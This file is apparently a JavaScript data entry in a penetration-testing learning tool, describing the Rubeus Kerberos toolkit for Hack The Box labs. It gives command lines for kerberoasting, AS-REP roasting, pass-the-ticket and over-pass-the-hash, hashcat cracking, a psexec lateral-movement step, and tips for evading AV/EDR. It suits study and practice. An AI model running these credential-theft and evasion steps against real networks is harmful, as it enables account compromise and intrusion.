// NullPath Tool — Rubeus (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'rubeus', name: 'Rubeus', category: ToolCategory.ACTIVE_DIRECTORY, tier: ToolTier.TIER_2,
  platforms: ['Windows'], website: 'https://github.com/GhostPack/Rubeus', github: 'https://github.com/GhostPack/Rubeus',
  attackPhases: [AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'C# Kerberos abuse toolkit — request, forge, and manipulate Kerberos tickets.',
    longDescription: 'Rubeus is a C# toolset for raw Kerberos interaction and abuse. It can request TGTs, perform Kerberoasting and AS-REP roasting, forge golden/silver tickets, and perform pass-the-ticket attacks. Essential for Windows post-exploitation and Active Directory privilege escalation.',
    keyCapabilities: [
      'Kerberoasting (TGS extraction)', 'AS-REP Roasting', 'TGT requests with password/hash/cert',
      'Pass-the-ticket', 'Over-pass-the-hash', 'S4U constrained delegation abuse',
      'Golden/Silver ticket forging', 'Ticket renewal and monitoring',
    ],
  },
  installation: { methods: [{ platform: 'Windows', command: 'Compile from source or download pre-compiled binary', notes: 'Requires .NET Framework on target' }], verifyCommand: 'Rubeus.exe -h', requiredPrivileges: 'Domain user (most attacks), Admin (some)' },
  coreConcepts: [
    { name: 'Key Actions', items: [
      { flag: 'kerberoast', name: 'Kerberoast', description: 'Request TGS tickets for service accounts → crack offline', difficulty: Difficulty.BEGINNER },
      { flag: 'asreproast', name: 'AS-REP Roast', description: 'Attack accounts with "Do not require pre-auth" → crack offline', difficulty: Difficulty.BEGINNER },
      { flag: 'hash', name: 'Hash', description: 'Calculate NTLM hash from password', difficulty: Difficulty.BEGINNER },
      { flag: 'tgtdeleg', name: 'TGT Delegation', description: 'Extract usable TGT from current session', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'ptt', name: 'Pass-the-Ticket', description: 'Inject a ticket into current session', difficulty: Difficulty.INTERMEDIATE },
      { flag: 's4u', name: 'S4U', description: 'Constrained delegation abuse', difficulty: Difficulty.ADVANCED },
      { flag: 'golden', name: 'Golden Ticket', description: 'Forge TGT with krbtgt hash (domain persistence)', difficulty: Difficulty.ADVANCED },
    ]},
  ],
  beginnerUsage: [
    { title: 'Kerberoast All Service Accounts', command: 'Rubeus.exe kerberoast /outfile:hashes.txt', explanation: 'Request TGS tickets for all SPNs (service accounts). Crack offline with hashcat -m 13100.', output: '[*] Found 3 user SPNs\n[*] SamAccountName         : svc_sql\n[*] ServicePrincipalName   : MSSQLSvc/db01.domain.htb\n[*] Hash written to hashes.txt', nextStep: 'hashcat -m 13100 hashes.txt rockyou.txt' },
    { title: 'AS-REP Roast', command: 'Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt', explanation: 'Find accounts without Kerberos pre-auth and extract crackable hashes.', nextStep: 'hashcat -m 18200 asrep.txt rockyou.txt' },
  ],
  intermediateUsage: [
    { title: 'Pass-the-Ticket', command: 'Rubeus.exe ptt /ticket:ticket.kirbi', explanation: 'Inject a Kerberos ticket into your current session for impersonation.' },
    { title: 'Over-Pass-the-Hash', command: 'Rubeus.exe asktgt /user:admin /rc4:NTLM_HASH /ptt', explanation: 'Request TGT using NTLM hash → inject into session. Effectively pass-the-hash via Kerberos.' },
    { title: 'Targeted Kerberoast', command: 'Rubeus.exe kerberoast /user:svc_admin /outfile:targeted.txt', explanation: 'Kerberoast a specific high-value service account.' },
  ],
  htbRecipes: [
    { name: 'Kerberoast → Crack → Lateral Movement', frequency: HTBFrequency.COMMON, difficulty: Difficulty.INTERMEDIATE, commands: [
      { step: 1, command: 'Rubeus.exe kerberoast /outfile:hashes.txt', description: 'Extract TGS hashes for service accounts' },
      { step: 2, command: 'hashcat -m 13100 hashes.txt rockyou.txt', description: 'Crack service account password' },
      { step: 3, command: 'psexec.py domain/svc_sql:cracked_pass@dc01.domain.htb', description: 'Use cracked creds for lateral movement' },
    ], seenIn: ['HTB Active', 'HTB Forest'] },
  ],
  commonMistakes: [
    { mistake: 'Not filtering Kerberoast results by encryption', why: 'RC4 encrypted tickets crack fast. AES256 takes much longer.', fix: 'Use /tgtdeleg to force RC4 downgrade, or prioritize RC4 hashes for cracking.' },
    { mistake: 'Running Rubeus from disk', why: 'AV/EDR detects Rubeus binary on disk.', fix: 'Use inline execution: execute-assembly in C2, or reflective loading.' },
  ],
  seeAlso: { tools: ['bloodhound', 'crackmapexec', 'impacket-getuserspns', 'hashcat', 'mimikatz'], technologies: [], externalLinks: [] },
};
